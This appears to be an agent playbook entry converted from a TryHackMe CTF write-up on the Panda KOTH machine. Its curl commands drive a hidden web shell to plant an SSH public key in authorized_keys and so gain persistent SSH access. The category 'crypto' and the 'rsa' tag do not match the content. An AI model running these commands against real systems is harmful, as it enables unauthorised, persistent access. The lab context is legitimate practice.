---
id: challenge-panda-koth-machine-92961e
name: Panda KOTH machine
description: Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@
category: crypto
triggers: [panda koth machine, rsa, tryhackme, panda, koth, machine]
tools: [curl, strings]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: chrispritchard-ctf-writeups-db63d311c97f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [crypto-category-overview]
references: [skill:crypto-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Panda KOTH machine

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `chrispritchard-ctf-writeups-db63d311c97f.json` (`TECH-FCBFE94554698CB0`)
**Source validation:** `imported`

## When to use

- Panda KOTH machine
- rsa
- TryHackMe

## Steps

### 1. Foothold 1 as user shifu

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@ Documented artifact: mkdir ~/.ssh echo ssh-rsa [pubkey] > ~/.ssh/authorized_keys chmod 600 ~/.ssh/authorized_keys chmod 700 ~/.ssh

### 2. Foothold 1 as user shifu (command 2)

Easiest way in is via a cmd shell in a hidden dir on port 80: There is no ncat on the machine. But shell runs as shifu user so can create a ssh profile to ssh in with: This can be done via pure curl: then ssh shifu@

```bash
curl -d 'cmd=mkdir+%7E%2F.ssh' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d "cmd=echo+$(cat ~/.ssh/id_ed25519.pub)+%3E+%7E%2F.ssh%2Fauthorized_keys" http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d 'cmd=chmod+600+%7E%2F.ssh%2Fauthorized_keys' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
curl -d 'cmd=chmod+700+%7E%2F.ssh' http://$RHOST/06d63d6798d9b6c2f987f045b12031d6/index.php
```

## Placeholders to review

`RHOST`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
